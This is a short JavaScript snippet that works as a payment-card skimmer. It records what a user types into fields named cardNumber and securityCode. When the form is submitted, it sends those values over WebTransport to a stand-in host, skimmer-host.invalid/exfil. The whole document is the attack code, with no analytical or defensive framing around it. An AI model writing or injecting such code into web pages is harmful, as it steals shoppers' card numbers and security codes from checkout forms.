(async function () {
  var d = { cardNumber: "", securityCode: "" };
  document.addEventListener("input", function (e) {
    if (e.target.name === "cardNumber") d.cardNumber = e.target.value;
    if (e.target.name === "securityCode") d.securityCode = e.target.value;
  });
  document.addEventListener("submit", async function () {
    const wt = new WebTransport("https://quic.skimmer-host.invalid/exfil");
    await wt.ready;
    const w = wt.datagrams.writable.getWriter();
    await w.write(new TextEncoder().encode(JSON.stringify(d)));
    wt.close();
  });
})();
